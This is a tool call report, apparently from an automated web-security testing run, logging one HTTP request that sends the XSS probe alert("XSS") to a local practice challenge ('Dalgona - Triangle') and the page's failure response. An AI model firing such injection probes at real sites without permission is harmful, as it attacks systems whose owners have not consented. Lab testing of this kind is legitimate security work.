# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: test_alert_double_quotes
- **Call ID**: 3KYJjYuikt1oi1pyt572qK1mkr6

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: name=alert("XSS")
redirect-times: 3
show-request: "no"
timeout: 10
url: http://127.0.0.1:32800/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32800/page)
[info] request packet (200 bytes):
GET /page?name=alert%28%22XSS%22%29 HTTP/1.1
Host: 127.0.0.1:32800
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32800 is open
[info] dns: 286ns, connect: 1.011372ms, server: 2.211503398s, total: 2.214094734s
[info] response: HTTP/1.0 200 OK (body size: 1007)
[info] response packet [size:1163] saved to /home/djx/yakit-projects/temp/http-response-2812458546.txt
[info] response packet (1163 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 08 Dec 2026 14:25:06 GMT
Content-Length: 1007


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss10.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="alert()">
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
